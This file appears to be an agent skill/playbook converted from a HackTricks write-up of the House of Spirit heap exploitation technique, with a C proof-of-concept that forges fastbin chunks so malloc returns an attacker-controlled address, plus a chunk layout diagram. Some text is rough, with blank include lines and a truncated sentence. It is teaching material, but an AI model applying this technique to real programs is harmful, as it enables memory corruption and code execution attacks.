---
id: challenge-house-of-spirit-cef4fa
name: House of Spirit
description: Be able to add into the tcache / fast bin an address so later it's possible to alloc it
category: pwn
triggers: [house of spirit, format_string, unknown, house, spirit]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-2a290b3cf34c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# House of Spirit

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-2a290b3cf34c.json` (`TECH-246C33D59BC03575`)
**Source validation:** `imported`

## When to use

- House of Spirit
- format_string
- Unknown

## Steps

### 1. Code

House of Spirit

```bash
#include 
#include 
#include 
#include 

// Code altered to add som prints from: https://heap-exploitation.dhavalkapil.com/attacks/house_of_spirit

struct fast_chunk {
  size_t prev_size;
  size_t size;
  struct fast_chunk *fd;
  struct fast_chunk *bk;
  char buf[0x20];               // chunk falls in fastbin size range
};

int main() {
  struct fast_chunk fake_chunks[2];   // Two chunks in consecutive memory
  void *ptr, *victim;

  ptr = malloc(0x30);

  printf("Original alloc address: %p\n", ptr);
  printf("Main fake chunk:%p\n", &fake_chunks[0]);
  printf("Second fake chunk for size: %p\n", &fake_chunks[1]);

  // Passes size check of "free(): invalid size"
  fake_chunks[0].size = sizeof(struct fast_chunk);

  // Passes "free(): invalid next size (fast)"
  fake_chunks[1].size = sizeof(struct fast_chunk);

  // Attacker overwrites a pointer that is about to be 'freed'
  // Point to .fd as it's the start of the content of the chunk
  ptr = (void *)&fake_chunks[0].fd;

  free(ptr);

  victim = malloc(0x30);
  printf("Victim: %p\n", victim);

  return 0;
}
```

### 2. Attack

Create fake chunks that bypasses security checks: you will need 2 fake chunks basically indicating in the correct positions the correct sizes Somehow manage to free the first fake chunk so it gets into the fast or tcache bin and then it's allocate it to overwrite that address The code from guyinatuxedo is great to understand the attack. Although this schema from the code summarises it pretty good: {% hint style="info" %} Note that it's necessary to create the second chunk in order to bypass some

```bash
/*
    this will be the structure of our two fake chunks:
    assuming that you compiled it for x64

    +-------+---------------------+------+
    | 0x00: | Chunk # 0 prev size | 0x00 |
    +-------+---------------------+------+
    | 0x08: | Chunk # 0 size      | 0x60 |
    +-------+---------------------+------+
    | 0x10: | Chunk # 0 content   | 0x00 |
    +-------+---------------------+------+
    | 0x60: | Chunk # 1 prev size | 0x00 |
    +-------+---------------------+------+
    | 0x68: | Chunk # 1 size      | 0x40 |
    +-------+---------------------+------+
    | 0x70: | Chunk # 1 content   | 0x00 |
    +-------+---------------------+------+

    for what we are doing the prev size values don't matter too much
    the important thing is the size values of the heap headers for our fake chunks
*/
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
